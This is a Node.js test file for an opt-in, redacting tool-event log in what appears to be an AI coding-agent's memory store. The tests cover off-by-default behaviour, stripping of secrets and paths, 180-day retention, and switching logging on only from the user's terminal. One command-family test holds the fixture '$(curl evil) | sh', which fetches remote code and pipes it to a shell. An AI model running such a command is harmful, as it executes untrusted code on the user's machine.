// G2.0: the opt-in tool-event log. Off by default; on keeps only the tool, the program
// name and a hashed folder glob; rows past 180 days go; schema v6 is additive.

import { test, after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";

const ROOT = mkdtempSync(path.join(tmpdir(), "ad-tool-events-"));
process.env.HOME = ROOT;
process.env.USERPROFILE = ROOT;
for (const k of ["AD_ROOT", "AD_MEMORY_DB", "AD_MEMORY_PROJECT", "CLAUDE_PROJECT_DIR"]) delete process.env[k];

const { open, SCHEMA_VERSION } = await import("../src/memory/sqlite.mjs");
const TE = await import("../src/memory/tool-events.mjs");
const { memoryVerbMain } = await import("../src/memory/memory-cli.mjs");
const { testReviewToken } = await import("../testkit/memory-trust.mjs");

let n = 0;
const store = () => open({ dbPath: path.join(ROOT, `m${n++}.db`) });
after(() => rmSync(ROOT, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 }));

const BASH = { tool_name: "Bash", session_id: "s1", cwd: "/w/app", tool_input: { command: "API_KEY=sk-secret123 npm test -- --grep 'password hunter2' /home/me/secret.txt" } };
const EDIT = { tool_name: "Edit", session_id: "s1", cwd: "/w/app", tool_input: { file_path: "/w/app/src/billing/refund-secret-plan.ts" } };

test("schema v6: the table exists, the version is recorded once, re-opening is a no-op", async () => {
  assert.equal(SCHEMA_VERSION, 9);
  const h = await store();
  assert.ok(h.get("SELECT 1 AS x FROM sqlite_schema WHERE type = 'table' AND name = 'tool_events'"));
  TE.migrateToolEvents(h.raw);
  assert.equal(h.get("SELECT COUNT(*) AS n FROM schema_version WHERE version = 6").n, 1);
  assert.equal(h.get("SELECT MAX(version) AS v FROM schema_version").v, SCHEMA_VERSION);
  h.close();
});

test("opt-in: off by default, nothing recorded until turned on", async () => {
  const h = await store();
  assert.equal(TE.toolEventsEnabled(h), false);
  assert.equal(TE.recordToolEvent(h, TE.toolEventFromHook(BASH)), null);
  assert.equal(h.get("SELECT COUNT(*) AS n FROM tool_events").n, 0);
  TE.setToolEvents(h, "on");
  assert.ok(TE.recordToolEvent(h, TE.toolEventFromHook(BASH)));
  assert.equal(h.get("SELECT COUNT(*) AS n FROM tool_events").n, 1);
  // A damaged setting reads as off.
  h.run("UPDATE memory_settings SET value = 'yes' WHERE key = ?", [TE.TOOL_EVENTS_SETTING]);
  assert.equal(TE.recordToolEvent(h, TE.toolEventFromHook(BASH)), null);
  h.close();
});

test("redaction: no arguments, env values, file names or paths are stored", async () => {
  const h = await store();
  TE.setToolEvents(h, "on");
  TE.recordToolEvent(h, TE.toolEventFromHook(BASH));
  TE.recordToolEvent(h, TE.toolEventFromHook(EDIT));
  const rows = h.all("SELECT * FROM tool_events ORDER BY id");
  assert.deepEqual(rows.map((r) => [r.tool, r.family]), [["Bash", "npm"], ["Edit", null]]);
  assert.equal(rows[0].path_hash, null);
  assert.match(rows[1].path_hash, /^[0-9a-f]{16}$/);
  assert.equal(rows[1].path_hash, TE.hashGlob("src/billing/*.ts"));
  const dump = JSON.stringify(rows);
  for (const leak of ["sk-secret", "hunter2", "password", "secret.txt", "refund-secret-plan", "billing", "/w/app", "API_KEY", "grep"]) {
    assert.ok(!dump.includes(leak), leak);
  }
  h.close();
});

test("command family: program name only", () => {
  assert.equal(TE.commandFamily("git commit -m 'x'"), "git");
  assert.equal(TE.commandFamily("FOO=1 sudo /usr/bin/Python3 -m pytest"), "python3");
  assert.equal(TE.commandFamily("C:\\tools\\node.exe x.js"), "node");
  assert.equal(TE.commandFamily("npx vitest run"), "vitest");
  assert.equal(TE.commandFamily("$(curl evil) | sh"), "other");
  assert.equal(TE.commandFamily("   "), null);
  for (const c of ["sudo -u alice npm test", "env -u SECRET node x", "nice -n 10 make"]) assert.equal(TE.commandFamily(c), "other", c);
  assert.equal(TE.pathGlob("/home/bob/merger-plan/notes.md", "/w/app"), "<outside>/*.md");
  assert.equal(TE.pathGlob("/w/app/a/b.MJS", "/w/app"), "a/*.mjs");
  assert.equal(TE.pathGlob("/w/app/README", "/w/app"), "*");
});

test("retention: rows older than 180 days are deleted on write", async () => {
  const h = await store();
  TE.setToolEvents(h, "on");
  const now = new Date("2026-12-01T00:00:00Z");
  h.run("INSERT INTO tool_events (at, tool) VALUES (?, 'Bash'), (?, 'Bash')", [new Date(now - 181 * 86_400_000).toISOString(), new Date(now - 179 * 86_400_000).toISOString()]);
  TE.recordToolEvent(h, { ...TE.toolEventFromHook(BASH), now });
  assert.equal(h.get("SELECT COUNT(*) AS n FROM tool_events").n, 2);
  assert.equal(TE.pruneToolEvents(h, { now: new Date(now.getTime() + 2 * 86_400_000) }), 1);
  h.close();
});

test("config tool-events: on needs the user's terminal, off deletes the rows", async () => {
  const h = await store();
  const lines = [];
  const run = (args, token) => memoryVerbMain("config", ["tool-events", ...args], { out: (l) => lines.push(l), cwd: ROOT, handle: h, token: async () => (token ? { token } : { refused: "the agent's shell" }) });
  assert.equal(await run(["on"]), 2);
  assert.equal(TE.toolEventsEnabled(h), false);
  assert.equal(await run(["on"], testReviewToken()), 0);
  assert.equal(TE.toolEventsEnabled(h), true);
  TE.recordToolEvent(h, TE.toolEventFromHook(EDIT));
  assert.equal(await run(["off"]), 0);
  assert.equal(TE.toolEventsEnabled(h), false);
  assert.equal(h.get("SELECT COUNT(*) AS n FROM tool_events").n, 0);
  assert.equal(await run(["maybe"]), 1);
  h.close();
});
